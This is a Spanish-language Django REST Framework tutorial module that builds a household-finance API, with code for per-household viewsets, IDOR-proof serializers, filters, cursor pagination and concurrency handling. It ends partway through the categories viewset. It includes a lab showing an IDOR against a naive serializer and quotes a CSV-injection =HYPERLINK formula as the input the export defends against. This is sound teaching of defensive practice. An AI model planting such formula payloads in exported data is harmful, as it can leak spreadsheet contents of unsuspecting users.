# 73 · Proyecto: la API

> **Objetivo:** exponer el dominio con DRF como en un proyecto real: recursos **anidados bajo el hogar** (*nested resources*) con una *view* base que aplica *permissions* por rol, *context* y hogar automáticamente; *serializers* que **impiden referenciar datos de otro hogar**; *filters*, búsqueda (*search*) y ordenación (*ordering*); *cursor pagination* con caída a paginación numérica (*page number pagination*) al ordenar; acciones de negocio (reordenar, recategorizar en bloque, exportar CSV en *streaming*); presupuestos con lo gastado calculado en una sola *query*; reconocimiento de comercios por similitud (*trigram similarity*); auditoría; y un *OpenAPI schema* sin avisos.
>
> **Módulos que se aplican:** 07, 09, 17, 32-39.

---

## 0. Entiéndelo primero

> Lee esta sección antes que el resto. Son diez minutos: el resto del módulo es el código completo de lo que verás aquí.

### El problema, con un ejemplo que ya conoces

Ya tienes los *models* (módulo 72) y el *permission* por hogar (módulo 71). Exponerlos con DRF parece fácil: un `ModelViewSet` y un `ModelSerializer` por *model*. Pero en una app con varios hogares aparecen problemas que un CRUD de tutorial no tiene:

1. **El IDOR que no se ve en la URL.** Ana crea un movimiento en **su** hogar con `{"categoria": 57}`, y la 57 es de otro hogar. Un `PrimaryKeyRelatedField` normal lo acepta: Ana acaba de descubrir que existe una categoría "Regalo sorpresa" en una casa ajena.
2. **Veinte *views* que repiten lo mismo**: comprobar la membresía, filtrar por hogar, pasar el hogar al *serializer*, guardarlo al crear… y la *view* número 21 se olvida de una.
3. **El *scroll* infinito repite filas.** Mientras bajas por la lista llega un movimiento nuevo y la página 2 vuelve a enseñar el último de la página 1.
4. **Las *queries* se multiplican**: el saldo de cada cuenta, el nombre de cada categoría, lo gastado de cada presupuesto… una *query* por fila (*N+1*).

Este módulo resuelve los cuatro con piezas reutilizables: *serializers* que solo ven el hogar de la URL (§1), *filters* con la misma regla (§2) y una *view* base, `DelHogarViewSet`, de la que heredan todos los recursos (§3).

### La idea en dos imágenes

![Las cinco puertas por las que puede llegar un id de otro hogar y la pieza que cierra cada una](img/73-frontera.svg)

- **El hogar es la frontera de seguridad**, y un id ajeno puede llegar por cinco sitios: el hogar de la URL, el objeto de la URL, el *body*, la *query string* o una lista de ids. Cada uno tiene su pieza, y todas viven en clases base: `HogarDesdeUrlMixin` y `DelHogarViewSet` (*views*), `DelHogarMixin` (*serializers*) y `_del_hogar` (*filters*).
- **`DelHogarViewSet`** reúne lo que repetirían veinte *views*: `permission_classes = [IsAuthenticated, RolEnHogar]`, `get_queryset()` filtrado por el hogar, `context["hogar"]` para el *serializer* y `perform_create()` que guarda el hogar. Un recurso nuevo es `modelo = …` y `serializer_class = …`.
- **`DelHogarMixin`** cambia el `queryset` de cada campo relacionado (`cuenta`, `categoria`, `padre`) por **solo los objetos del hogar**: un id ajeno se trata como si no existiera (400).

![Page number frente a cursor cuando llegan filas nuevas](img/73-paginacion.svg)

- ***Cursor pagination*** para el listado de movimientos: la página siguiente empieza "después de este `(fecha, id)`", así que las filas nuevas no desplazan nada y la *query* usa el *index* `(hogar, -fecha, -id)` del módulo 72. Si el usuario ordena por otro campo, Gastos vuelve a la paginación numérica (`paginator`, §3).
- **El cursor guarda `(fecha, id)` entero (*keyset*).**
  - **DRF guarda solo el primer campo** del orden y desempata con un *offset* (módulo 37 §5): vale si ese campo es casi único, como un `DateTimeField` con microsegundos.
  - **Aquí no lo es**: `fecha` es un `DateField`, y una importación mete 300 filas del mismo día. El cursor de DRF sería "día 15, saltar 250", un `OFFSET`: más lento al bajar, y con repetidos si entran filas de ese día mientras se pagina.
  - **`PaginacionCursor` guarda `(fecha, id)`** (`core/api/paginacion.py`, módulo 71) y pide `WHERE fecha < f OR (fecha = f AND id < i)`, con el mismo *index*. De `CursorPagination` solo hereda el esquema OpenAPI y el formato `next`/`previous`. El test de los 120 movimientos del mismo día lo comprueba, también hacia atrás.

| | `PageNumberPagination` (`?page=7`) | `CursorPagination` (`?cursor=…`) |
|---|---|---|
| Total y saltar a la página 7 | **Sí** | No |
| Filas que llegan mientras paginas | Repite o salta filas | **Estable** |
| Coste en la página 1.000 | `OFFSET`: lee y descarta todo lo anterior | **Constante** (*index*) |
| Orden | Cualquiera | Fijo y único (aquí `-fecha, -id`) |
| En Gastos | Hogares, tickets… y movimientos con `?ordering=` | Movimientos (*scroll* infinito) |

Cuentas, categorías y presupuestos no se paginan (`pagination_class = None`): son listas cortas que Angular necesita enteras para los desplegables.

### Pruébalo: un id ajeno en el *body*

> 📁 **Dónde:** carpeta nueva `~/cursos/labs/73-frontera/`, fuera de Gastos. Crea ahí `frontera.py` con el código de abajo y ejecútalo con el comando. No necesitas proyecto de Django ni *virtual environment*: `uv run --with` instala lo necesario para esa ejecución y el propio archivo configura Django con `settings.configure()` (ver [Los laboratorios](../00-preparacion/00-entorno.md#los-laboratorios-pruébalo), en el módulo 00).

```python
# frontera.py: un id de OTRO hogar en el body de la request (el IDOR que no se ve en la URL)
import django
from django.conf import settings

settings.configure(DATABASES={"default": {"ENGINE": "django.db.backends.sqlite3", "NAME": ":memory:"}},
                   INSTALLED_APPS=["django.contrib.contenttypes", "django.contrib.auth", "rest_framework", "__main__"])
django.setup()
from django.db import connection, models
from rest_framework import serializers

class Hogar(models.Model):
    class Meta: app_label = "__main__"

class Categoria(models.Model):
    hogar = models.ForeignKey(Hogar, on_delete=models.CASCADE)
    nombre = models.CharField(max_length=60)
    class Meta: app_label = "__main__"

class DelHogarMixin:                                        # la pieza de finanzas/api/serializers.py
    campos_del_hogar: dict = {}
    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        hogar = self.context.get("hogar")
        for campo, modelo in self.campos_del_hogar.items():
            if campo in self.fields and hogar is not None:
                self.fields[campo].queryset = modelo.objects.filter(hogar=hogar)

class MovimientoIngenuo(serializers.Serializer):
    concepto = serializers.CharField()
    categoria = serializers.PrimaryKeyRelatedField(queryset=Categoria.objects.all())

class MovimientoSeguro(DelHogarMixin, MovimientoIngenuo):
    campos_del_hogar = {"categoria": Categoria}

with connection.schema_editor() as e:
    e.create_model(Hogar); e.create_model(Categoria)
mio, ajeno = Hogar.objects.create(), Hogar.objects.create()
Categoria.objects.create(hogar=mio, nombre="Comida")
secreta = Categoria.objects.create(hogar=ajeno, nombre="Regalo sorpresa")

datos = {"concepto": "Cena", "categoria": secreta.pk}         # el usuario de "mio" prueba ids
for clase in (MovimientoIngenuo, MovimientoSeguro):
    s = clase(data=datos, context={"hogar": mio})
    if s.is_valid():
        print(f"{clase.__name__:17} ✓ aceptado: categoría «{s.validated_data['categoria'].nombre}» (¡de otro hogar!)")
    else:
        print(f"{clase.__name__:17} ✕ 400: {s.errors['categoria'][0]}")
```

```bash
uv run --with 'django==6.1.*' --with 'djangorestframework==3.18.*' python frontera.py
```

```text
MovimientoIngenuo ✓ aceptado: categoría «Regalo sorpresa» (¡de otro hogar!)
MovimientoSeguro  ✕ 400: Invalid pk "2" - object does not exist.
```

Lo que tienes que ver:

- **La URL estaba bien** (el hogar de Ana) y el *permission* también. El agujero estaba en un campo del *body*: el *queryset* por defecto de `PrimaryKeyRelatedField` es `Categoria.objects.all()`, de **todos** los hogares.
- **El error no distingue** entre "no existe" y "es de otro hogar" (`object does not exist`): no revela nada. Con `LANGUAGE_CODE = "es"`, Gastos responde lo mismo en castellano ("Clave primaria … inválida").
- **El hogar llega por el `context`**, que en Gastos rellena `DelHogarViewSet.get_serializer_context()`. Si una *view* no lo pasara, `hogar is None` y el campo se quedaría con el *queryset* de todos: por eso esa pieza está en la clase base y no en cada *view*.

### Para qué sirve cada pieza (y qué pasa si falta)

| Pieza | Problema que resuelve | Si la olvidas… |
|---|---|---|
| `DelHogarViewSet` | Membresía, rol, *queryset*, *context* y hogar al crear, en una clase | Cada *view* lo repite… y una lo olvida |
| `DelHogarMixin` (*serializers*) | Los campos relacionados solo aceptan objetos del hogar | IDOR por el *body* (el "Pruébalo") |
| `_del_hogar` en el `FilterSet` | `?cuenta=` y `?categoria=` solo del hogar | El *filter* confirma que existe una cuenta ajena |
| `roles_por_metodo` / `roles_por_accion` | Cuentas y presupuestos, solo admin; borrar movimientos y categorías, admin | Un `miembro` borra el historial de todos (o, con una categoría, sus hijas y sus presupuestos) |
| `annotate(Sum(...))` / `Subquery` | Saldo y "gastado" en la misma *query* | *N+1*: una *query* por cuenta o por presupuesto |
| `con_detalle()` (`select_related`) | Cuenta, categoría y comercio en un `JOIN` | Tres *queries* más por movimiento listado |
| *Cursor pagination* | *Scroll* infinito estable y rápido | Filas repetidas y `OFFSET` cada vez más lento |
| `bulk_update` en `reordenar` | Una *query* para N categorías (el *drag and drop* de Angular) | N `UPDATE` por cada arrastre |
| `StreamingHttpResponse` **con un generador asíncrono** en `exportar` | CSV de 50.000 filas sin cargarlo en memoria | Con ASGI, un generador síncrono se consume **entero** antes del primer byte: cientos de MB y un *timeout* |
| `texto_csv` en `exportar` | El concepto del banco `=HYPERLINK(…)` se abre como texto, no como fórmula (*CSV injection*) | La hoja de cálculo de quien exporta ejecuta lo que escribió un tercero |
| `registrar` (auditoría) | Quién cambió qué y cuándo, con el *diff* | Soporte no puede explicar "¿quién ha borrado esto?" |
| `extend_schema` | *OpenAPI schema* sin avisos (y tipos de Angular correctos) | Angular trabaja con tipos `any` o equivocados |

### Dónde encaja en Gastos

- **Antes**: el módulo 71 dio `HogarDesdeUrlMixin`, `RolEnHogar`, el formato de error y la *pagination* de `core`; el 72, los *models*, `MovimientoQuerySet` y los *indexes*.
- **Aquí**: `finanzas/api/serializers.py` (`DelHogarMixin`), `filters.py` (`MovimientoFilter`, `_del_hogar`), `views.py` (`DelHogarViewSet` y los *ViewSets* de cuentas, categorías, movimientos y presupuestos) y `urls.py`, colgados de `/api/v1/hogares/{h}/` en `config/api_urls.py`; en `core/`, `hojas_de_calculo.py` (el texto de un CSV, sin fórmulas).
- **Después**: tickets (74), importaciones (75) y el resto de recursos del hogar heredan de `DelHogarViewSet`; el *frontend* (80-81) consume esta API con los tipos generados del *OpenAPI schema*, y el *drag and drop* de categorías llama a `reordenar`.

### Compruébalo (sin mirar arriba)

<details>
<summary>1. Ana (hogar 3) hace <code>GET /hogares/3/movimientos/99/</code> y el 99 es del hogar 4. ¿Quién lo para y qué responde?</summary>

`get_queryset()` de `DelHogarViewSet`, que filtra por `hogar=self.hogar`: el 99 no está en ese *queryset*, así que `get_object()` da **404**. La membresía (hogar 3) era correcta; lo que no existe "para ella" es el objeto.
</details>

<details>
<summary>2. ¿Por qué el listado de movimientos usa cursor y no <code>?page=</code>?</summary>

Porque es un *scroll* infinito sobre una tabla que crece mientras miras (tickets, importaciones): con `OFFSET`, una fila nueva desplaza las páginas y repite o salta movimientos, y además `OFFSET` es más lento cuanto más bajas. El cursor sigue "después de este `(fecha, id)`" y usa el *index*.
</details>

<details>
<summary>3. <code>POST …/recategorizar/ {"ids": [5, 99], "categoria": 12}</code> y el 99 es de otro hogar. ¿Qué pasa?</summary>

La categoría 12 la valida `DelHogarMixin` (si es ajena, 400). Los ids se aplican con un `update()` sobre `self.get_queryset()`, ya filtrado por el hogar: el 99 simplemente no está y **se ignora**. Nunca `Movimiento.objects.filter(pk__in=ids).update(...)` a secas.
</details>

<details>
<summary>4. El saldo de cada cuenta, ¿con un <code>SerializerMethodField</code> que haga <code>cuenta.movimientos.aggregate(...)</code>?</summary>

No: sería una *query* por cuenta (*N+1*). Gastos lo calcula en el `get_queryset()` con `annotate(saldo=Coalesce(Sum("movimientos__importe"), 0))`: una sola *query* para todas, y el *serializer* solo lee el campo `saldo`.
</details>

<details>
<summary>5. El concepto de un movimiento importado del banco es <code>=HYPERLINK("https://…";"Ver")</code>. ¿Qué pasa cuando alguien del hogar exporta el CSV y lo abre en Excel?</summary>

Nada: `exportar` pasa cada celda de texto por `texto_csv`, que le pone un apóstrofo delante, y la hoja de cálculo la abre como texto. Sin eso, Excel la ejecutaría como fórmula (*CSV injection*): un enlace que se lleva datos de la hoja. El importe (`-12,50`) no lleva apóstrofo, porque es un número.
</details>

> **Ahora sí, el detalle.** Los *serializers* con el hogar como frontera (§1), los *filters* (§2), la *view* base y todos los *ViewSets* con sus acciones (§3) y los tests de la matriz de *permissions* (§4). Si te pierdes, vuelve a las dos imágenes de arriba.

---

## 1. Serializers: el hogar como frontera de seguridad

```python
# finanzas/api/serializers.py
import re
from decimal import Decimal
from zoneinfo import ZoneInfo

from django.utils import timezone
from rest_framework import serializers

from finanzas.models import Categoria, Comercio, Cuenta, Movimiento, Presupuesto


class DelHogarMixin:
    """Limita los campos relacionados al hogar de la URL: no se puede apuntar a datos de otro hogar (módulo 33)."""

    campos_del_hogar: dict[str, type] = {}

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        hogar = self.context.get("hogar")
        for campo, modelo in self.campos_del_hogar.items():
            if campo in self.fields and hogar is not None:
                self.fields[campo].queryset = modelo.objects.filter(hogar=hogar)


def repetido(serializer, modelo, **campos) -> bool:
    """¿Hay otro objeto del hogar con estos valores? Lo que comprueba una UniqueConstraint que incluye `hogar`.

    DRF no la valida porque `hogar` no es un campo del serializer: sin esto, el duplicado llegaría a la base
    de datos y sería un IntegrityError (500) en vez de un error del campo (400).
    """
    otros = modelo.objects.filter(hogar=serializer.context["hogar"], **campos)
    if serializer.instance is not None:
        otros = otros.exclude(pk=serializer.instance.pk)  # al editar, el propio objeto no cuenta
    return otros.exists()


class CuentaSerializer(serializers.ModelSerializer):
    saldo = serializers.DecimalField(max_digits=14, decimal_places=2, read_only=True)

    class Meta:
        model = Cuenta
        fields = ["id", "nombre", "tipo", "iban", "activa", "saldo"]

    def validate_nombre(self, valor):
        if repetido(self, Cuenta, nombre=valor):
            raise serializers.ValidationError("Ya hay una cuenta con ese nombre.")
        return valor


class CategoriaSerializer(DelHogarMixin, serializers.ModelSerializer):
    campos_del_hogar = {"padre": Categoria}

    class Meta:
        model = Categoria
        fields = ["id", "nombre", "padre", "color", "icono", "orden", "es_ingreso"]

    def validate_color(self, valor):
        if not re.fullmatch(r"#[0-9a-fA-F]{6}", valor):
            raise serializers.ValidationError("El color debe tener el formato #rrggbb.")
        return valor

    def validate(self, datos):
        # En un PATCH, lo que no llega se queda como estaba
        padre = datos["padre"] if "padre" in datos else getattr(self.instance, "padre", None)
        nombre = datos.get("nombre", getattr(self.instance, "nombre", None))
        if padre:
            if self.instance is not None and padre.pk == self.instance.pk:
                raise serializers.ValidationError({"padre": "Una categoría no puede ser su propia madre."})
            if padre.padre_id:
                raise serializers.ValidationError({"padre": "Solo se permiten dos niveles de categorías."})
            if self.instance is not None and self.instance.hijas.exists():
                raise serializers.ValidationError({"padre": "Una categoría con subcategorías no puede colgar de otra."})
        if repetido(self, Categoria, padre=padre, nombre=nombre):
            raise serializers.ValidationError({"nombre": "Ya hay una categoría con ese nombre en este nivel."})
        return datos


class ReordenarSerializer(serializers.Serializer):
    ids = serializers.ListField(child=serializers.IntegerField(), allow_empty=False)


class ComercioSerializer(serializers.ModelSerializer):
    class Meta:
        model = Comercio
        fields = ["id", "nombre"]


class MovimientoSerializer(DelHogarMixin, serializers.ModelSerializer):
    campos_del_hogar = {"cuenta": Cuenta, "categoria": Categoria}
    cuenta_nombre = serializers.CharField(source="cuenta.nombre", read_only=True)
    categoria_nombre = serializers.CharField(source="categoria.nombre", read_only=True, default=None, allow_null=True)
    categoria_color = serializers.CharField(source="categoria.color", read_only=True, default=None, allow_null=True)
    comercio = ComercioSerializer(read_only=True)
    num_adjuntos = serializers.IntegerField(read_only=True, default=0)

    class Meta:
        model = Movimiento
        fields = [
            "id",
            "fecha",
            "importe",
            "concepto",
            "cuenta",
            "cuenta_nombre",
            "categoria",
            "categoria_nombre",
            "categoria_color",
            "comercio",
            "etiquetas",
            "notas",
            "origen",
            "revisado",
            "num_adjuntos",
            "creado",
            "version",  # la lista edita en línea (la categoría): el If-Match sale de aquí (módulo 39)
        ]
        read_only_fields = ["origen", "creado"]

    def validate_importe(self, valor: Decimal) -> Decimal:
        if valor == 0:
            raise serializers.ValidationError("El importe no puede ser cero.")
        return valor

    def validate_fecha(self, valor):
        # "Hoy" es el del hogar (su zona horaria, RNF7), no el del servidor: en Auckland ya es mañana
        hogar = self.context.get("hogar")
        if valor > timezone.localdate(timezone=ZoneInfo(hogar.zona_horaria) if hogar else None):
            raise serializers.ValidationError("La fecha no puede ser futura.")
        return valor

    def validate_etiquetas(self, valor: list[str]) -> list[str]:
        return sorted({e.strip().lower() for e in valor if e.strip()})


class RecategorizarSerializer(DelHogarMixin, serializers.Serializer):
    campos_del_hogar = {"categoria": Categoria}
    ids = serializers.ListField(child=serializers.IntegerField(), allow_empty=False, max_length=1000)
    categoria = serializers.PrimaryKeyRelatedField(queryset=Categoria.objects.none())


class PresupuestoSerializer(DelHogarMixin, serializers.ModelSerializer):
    campos_del_hogar = {"categoria": Categoria}
    gastado = serializers.DecimalField(max_digits=12, decimal_places=2, read_only=True)
    porcentaje = serializers.SerializerMethodField()

    class Meta:
        model = Presupuesto
        fields = ["id", "categoria", "mes", "importe", "gastado", "porcentaje"]

    def get_porcentaje(self, p) -> int | None:
        gastado = getattr(p, "gastado", None)
        return None if gastado is None else int(abs(gastado) / p.importe * 100)

    def validate_importe(self, valor: Decimal) -> Decimal:
        if valor <= 0:
            raise serializers.ValidationError("El importe debe ser mayor que cero.")
        return valor

    def validate_mes(self, valor):
        return valor.replace(day=1)

    def validate(self, datos):
        categoria = datos.get("categoria", getattr(self.instance, "categoria", None))
        mes = datos.get("mes", getattr(self.instance, "mes", None))
        if repetido(self, Presupuesto, categoria=categoria, mes=mes):
            raise serializers.ValidationError({"categoria": "Ya hay un presupuesto de esta categoría para ese mes."})
        return datos


class MesQuerySerializer(serializers.Serializer):
    mes = serializers.DateField(input_formats=["%Y-%m"], required=False, help_text="AAAA-MM (por defecto, el actual)")

    def validate_mes(self, mes):
        # Un año razonable: la evolución del dashboard (77) retrocede 11 meses y ?mes=0001-05 llegaría al año 0
        if not 2000 <= mes.year <= timezone.localdate().year + 1:
            raise serializers.ValidationError("Un mes entre 2000 y el año que viene.")
        return mes
```

`MesQuerySerializer` es para los *query params* lo que los demás para el *body*: `?mes=2026-10` llega a la *view* como una fecha, y `?mes=octubre` es un 400 con su campo. Con el texto tal cual (`qs.filter(mes=f"{mes}-01")`), el ORM no permite *SQL injection* (siempre usa parámetros), pero la fecha mal escrita revienta al convertirla: un 500. Ningún valor que llega del usuario (*body*, *query params*, *headers*, la URL) se usa sin pasar por un *serializer* o un *filter*.

`DelHogarMixin` es la pieza clave de seguridad (módulo 33): sustituye el `queryset` de cada campo relacionado por **solo los objetos del hogar de la URL**. Sin él, un usuario podría crear un movimiento en su hogar con `"categoria": 57` de otro hogar (y descubrir así que existe). El hogar llega por el `context`, que rellena la *view*.

Las reglas del *model* (módulo 72) se repiten aquí a propósito: la *constraint* es la garantía, y el *serializer* la convierte en un 400 con su campo. Si una regla solo existiera en la base de datos, el dato llegaría al `INSERT` y el `IntegrityError` sería un 500.

DRF genera solo los *validators* de unicidad cuyos campos están todos en el *serializer*. Las `UniqueConstraint` que incluyen `hogar` no los tienen (el hogar sale de la URL), y de eso se encarga `repetido()`.

En un `ModelSerializer` el campo de una relación se genera solo, con `Modelo.objects.all()`: por eso el *mixin* es imprescindible. En un `Serializer` a mano (`RecategorizarSerializer`) lo declaramos con `.none()`: si alguien olvidara pasar el hogar, no validaría ningún id en vez de validarlos todos (cerrado por defecto).

La jerarquía es otro caso. Dos niveles significa que la madre no tiene madre, que una categoría no es su propia madre y que una categoría con hijas no cuelga de otra. Esas tres se comprueban **leyendo**, y ninguna *constraint* las respalda, así que dos peticiones a la vez pueden cumplirlas cada una y romperlas entre las dos. X, Y y Z son tres categorías raíz:

| Momento | Petición A: `PATCH X {"padre": Y}` | Petición B: `PATCH Y {"padre": Z}` |
|---|---|---|
| 1 | lee: Y es raíz ✓, X no tiene hijas ✓ | — |
| 2 | — | lee: Z es raíz ✓, Y no tiene hijas ✓ (A aún no ha hecho *commit*) |
| 3 | guarda X bajo Y y hace *commit* | — |
| 4 | — | guarda Y bajo Z → **Z › Y › X: tres niveles** |

Cada una cumplía la regla con lo que leyó. Por eso `CategoriaViewSet` valida y guarda dentro de una transacción con las categorías del hogar bloqueadas (`_bloquear_arbol`, §3.3): B espera al *commit* de A, vuelve a leer, ve que Y ya tiene una hija y responde 400. El test, con dos hilos, es `finanzas/tests/test_concurrencia_categorias.py`.

## 2. *Filters*

```python
# finanzas/api/filters.py
import django_filters
from django.db.models import Q
from rest_framework.filters import OrderingFilter

from finanzas.models import Categoria, Cuenta, Movimiento


def _del_hogar(modelo):
    def queryset(request):
        vista = request.parser_context["view"] if request else None
        return modelo.objects.filter(hogar=vista.hogar) if vista and not vista.es_esquema() else modelo.objects.none()

    return queryset


class OrdenConDesempate(OrderingFilter):
    """El orden que pida el cliente y, al final, siempre -id. Con ?ordering=importe y diez suscripciones de 13 €,
    PostgreSQL no garantiza el orden entre empates: con la paginación por número, una fila saldría en dos páginas o
    en ninguna. La misma idea que el keyset del cursor (módulo 37)."""

    def get_ordering(self, request, queryset, view):
        orden = super().get_ordering(request, queryset, view)
        if orden and not any(c.lstrip("-") in ("id", "pk") for c in orden):
            orden = [*orden, "-id"]
        return orden


class MovimientoFilter(django_filters.FilterSet):
    fecha = django_filters.DateFromToRangeFilter()  # ?fecha_after=&fecha_before=
    importe_min = django_filters.NumberFilter(field_name="importe", lookup_expr="gte")
    importe_max = django_filters.NumberFilter(field_name="importe", lookup_expr="lte")
    cuenta = django_filters.ModelMultipleChoiceFilter(queryset=_del_hogar(Cuenta))
    categoria = django_filters.ModelMultipleChoiceFilter(method="filtrar_categoria", queryset=_del_hogar(Categoria))
    sin_categoria = django_filters.BooleanFilter(field_name="categoria", lookup_expr="isnull")
    tipo = django_filters.ChoiceFilter(choices=[("gasto", "Gastos"), ("ingreso", "Ingresos")], method="filtrar_tipo")
    etiqueta = django_filters.CharFilter(field_name="etiquetas", lookup_expr="contains", method="filtrar_etiqueta")

    class Meta:
        model = Movimiento
        fields = ["fecha", "cuenta", "categoria", "origen", "revisado"]

    def filtrar_categoria(self, qs, name, categorias):
        """Una categoría padre incluye a sus hijas."""
        if not categorias:
            return qs
        return qs.filter(Q(categoria__in=categorias) | Q(categoria__padre__in=categorias))

    def filtrar_tipo(self, qs, name, valor):
        return qs.gastos() if valor == "gasto" else qs.ingresos()

    def filtrar_etiqueta(self, qs, name, valor):
        return qs.filter(etiquetas__contains=[valor.lower()])
```

- Los `queryset` de los *filters* por cuenta/categoría también se limitan al hogar (módulo 37): una función que recibe la *request*.
- Filtrar por una categoría **padre** incluye sus hijas (`Q(...) | Q(...)`).
- `tipo` reutiliza los métodos del *queryset* propio (módulo 08).

Combinados, en la URL de `GET /api/v1/hogares/{h}/movimientos/`:

| Quiero… | *Query string* |
|---|---|
| los gastos de octubre | `?tipo=gasto&fecha_after=2026-10-01&fecha_before=2026-10-31` |
| los de dos cuentas | `?cuenta=1&cuenta=2` |
| los de "Comida" y sus hijas | `?categoria=3` |
| los que no tienen categoría | `?sin_categoria=true` |
| los de la etiqueta "vacaciones" | `?etiqueta=vacaciones` |
| los que contienen "mercadona", los gastos más grandes primero | `?search=mercadona&ordering=importe` (con `ordering`, la paginación pasa a ser por número, §3.4) |

## 3. *Views*

**Antes de escribir las *views*.** Importan piezas de `core` que Gastos aún no tiene. Tráelas del módulo 39, Parte C:

- `core/api/condiciones.py` (`If-Match`, `ETag` y `VersionCambiada`) y `core/idempotencia.py` (`Idempotency-Key`), tal cual.
- El *model* `ClaveIdempotencia` en `core/models.py`, y `uv run python manage.py makemigrations core`.
- La *task* `core.tasks.purgar_claves_idempotencia` y el primer `CELERY_BEAT_SCHEDULE` de Gastos, en `config/settings/base.py`:

  ```python
  from celery.schedules import crontab

  CELERY_BEAT_SCHEDULE = {
      "purgar-claves-idempotencia": {  # módulo 39
          "task": "core.tasks.purgar_claves_idempotencia",
          "schedule": crontab(minute=0, hour=3),
      },
  }
  ```

Y tres archivos nuevos de este módulo, más abajo: `finanzas/services/comercios.py`, `core/streaming.py` y `core/hojas_de_calculo.py`.

### 3.1 La base: `DelHogarViewSet`

```python
# finanzas/api/views.py
import csv

from django.db import IntegrityError, transaction
from django.db.models import Count, DecimalField, F, OuterRef, Q, RestrictedError, Subquery, Sum, Value
from django.db.models.functions import Coalesce
from django.forms.models import model_to_dict
from django.http import StreamingHttpResponse
from django_filters.rest_framework import DjangoFilterBackend
from drf_spectacular.utils import OpenApiParameter, OpenApiResponse, extend_schema
from rest_framework import serializers, status, viewsets
from rest_framework.decorators import action
from rest_framework.filters import SearchFilter
from rest_framework.permissions import IsAuthenticated
from rest_framework.response import Response

from core.api.condiciones import CABECERA_IF_MATCH, VersionCambiada, etag_de, version_esperada
from core.api.paginacion import PaginacionCursor, PaginacionEstandar
from core.auditoria import registrar
from core.hojas_de_calculo import texto_csv
from core.idempotencia import CABECERA_IDEMPOTENCIA, idempotente
from core.models import RegistroAuditoria
from core.streaming import en_asincrono
from finanzas.exceptions import CuentaConMovimientos
from finanzas.models import Categoria, Cuenta, Movimiento, Presupuesto
from finanzas.services.comercios import reconocer_comercio
from finanzas.querysets import MesSiguiente
from hogares.models import Membresia
from hogares.permissions import HogarDesdeUrlMixin, RolEnHogar

from .filters import MovimientoFilter, OrdenConDesempate
from .serializers import (
    CategoriaSerializer,
    CuentaSerializer,
    MesQuerySerializer,
    MovimientoSerializer,
    PresupuestoSerializer,
    RecategorizarSerializer,
    ReordenarSerializer,
)


class DelHogarViewSet(HogarDesdeUrlMixin, viewsets.ModelViewSet):
    """Base de los recursos anidados en /hogares/{h}/…: permisos por rol, contexto y hogar automáticos."""

    permission_classes = [IsAuthenticated, RolEnHogar]
    modelo = None

    def get_queryset(self):
        if self.es_esquema():
            return self.modelo.objects.none()
        return self.modelo.objects.filter(hogar=self.hogar)

    def get_serializer_context(self):
        contexto = super().get_serializer_context()
        if not self.es_esquema():
            contexto["hogar"] = self.hogar
        return contexto

    def perform_create(self, serializer):
        serializer.save(hogar=self.hogar)
```

### 3.2 Cuentas

```python
# finanzas/api/views.py (sigue)
class CuentaViewSet(DelHogarViewSet):
    modelo = Cuenta
    serializer_class = CuentaSerializer
    pagination_class = None
    roles_por_metodo = {
        "GET": Membresia.Rol.LECTOR,
        "POST": Membresia.Rol.ADMIN,
        "PUT": Membresia.Rol.ADMIN,
        "PATCH": Membresia.Rol.ADMIN,
        "DELETE": Membresia.Rol.ADMIN,
    }

    def get_queryset(self):
        return (
            super()
            .get_queryset()
            .annotate(saldo=Coalesce(Sum("movimientos__importe"), Value(0), output_field=DecimalField()))
            .order_by("nombre")
        )

    # validate_nombre mira antes de guardar, pero dos peticiones con el mismo nombre a la vez pasan las dos esa
    # comprobación, y la segunda choca con la UniqueConstraint: el mismo error de campo, no un 500. En un savepoint,
    # para que la transacción de la petición siga viva. El nombre de la constraint, de psycopg (diag), no del mensaje
    def _guardar(self, serializer, **extra):
        try:
            with transaction.atomic():
                serializer.save(**extra)
        except IntegrityError as e:
            if getattr(getattr(e.__cause__, "diag", None), "constraint_name", None) == "cuenta_nombre_unico_por_hogar":
                raise serializers.ValidationError({"nombre": ["Ya hay una cuenta con ese nombre."]}) from e
            raise

    def perform_create(self, serializer):
        self._guardar(serializer, hogar=self.hogar)

    def perform_update(self, serializer):
        self._guardar(serializer)

    def perform_destroy(self, instance):
        try:
            instance.delete()
        except RestrictedError:  # Movimiento.cuenta es RESTRICT: el historial no se borra con la cuenta
            raise CuentaConMovimientos() from None
```

**Dos cuentas con el mismo nombre a la vez.** `validate_nombre` (en el *serializer*) comprueba que el nombre no exista en el hogar **antes** de guardar. Pero dos peticiones a la vez pasan las dos esa comprobación (ninguna ve aún la cuenta de la otra), y la segunda choca con la *constraint* `cuenta_nombre_unico_por_hogar`: un `IntegrityError`, que sin más sería un 500. `_guardar` guarda en un *savepoint* y traduce **esa** *constraint* (por su nombre, que psycopg da en `diag.constraint_name`, sin leer el mensaje) al mismo error de campo que `validate_nombre`. La comprobación previa sigue haciendo falta: da el error bonito en el caso normal; la *constraint* es la garantía. 🔎 El test (`test_escrituras_seguras.py`) salta la comprobación previa, como si la otra petición ya la hubiera pasado, y espera el 400 en POST y en PATCH; sin `_guardar`, los dos fallan con el `IntegrityError`.

Borrar una cuenta con movimientos lo impide `on_delete=RESTRICT` (módulo 72), pero `RestrictedError` no es un error de la API: se traduce a un error de dominio (*domain error*) con el formato del módulo 38, igual que los de `hogares`:

```python
# finanzas/exceptions.py
from django.utils.translation import gettext_lazy as _

from core.exceptions import ErrorDeDominio


class CuentaConMovimientos(ErrorDeDominio):
    codigo = "cuenta_con_movimientos"
    mensaje = _("La cuenta tiene movimientos: desactívala en lugar de borrarla.")
```

### 3.3 Categorías

```python
# finanzas/api/views.py (sigue)
class CategoriaViewSet(DelHogarViewSet):
    modelo = Categoria
    serializer_class = CategoriaSerializer
    pagination_class = None
    # Borrar una raíz borra sus hijas y sus presupuestos (CASCADE) y deja sin categoría sus movimientos: como borrar
    # un presupuesto, cosa del administrador. Crear, renombrar y reordenar, cualquier miembro
    roles_por_accion = {"destroy": Membresia.Rol.ADMIN}

    @transaction.atomic
    def perform_destroy(self, instance):
        registrar(instance, RegistroAuditoria.Accion.BORRAR, self.request.user)
        instance.delete()

    # La regla de los dos niveles se comprueba LEYENDO (validate: el padre es raíz, la que se cuelga no tiene hijas).
    # Dos peticiones a la vez la cumplirían cada una con lo que leyó (A cuelga X de Y; B, Y de Z) y entre las dos
    # dejarían tres niveles. Así, validar y guardar van en una transacción con el árbol del hogar bloqueado: la segunda
    # espera al commit de la primera y valida con lo que ya hay (en orden de pk: sin deadlocks entre ellas).
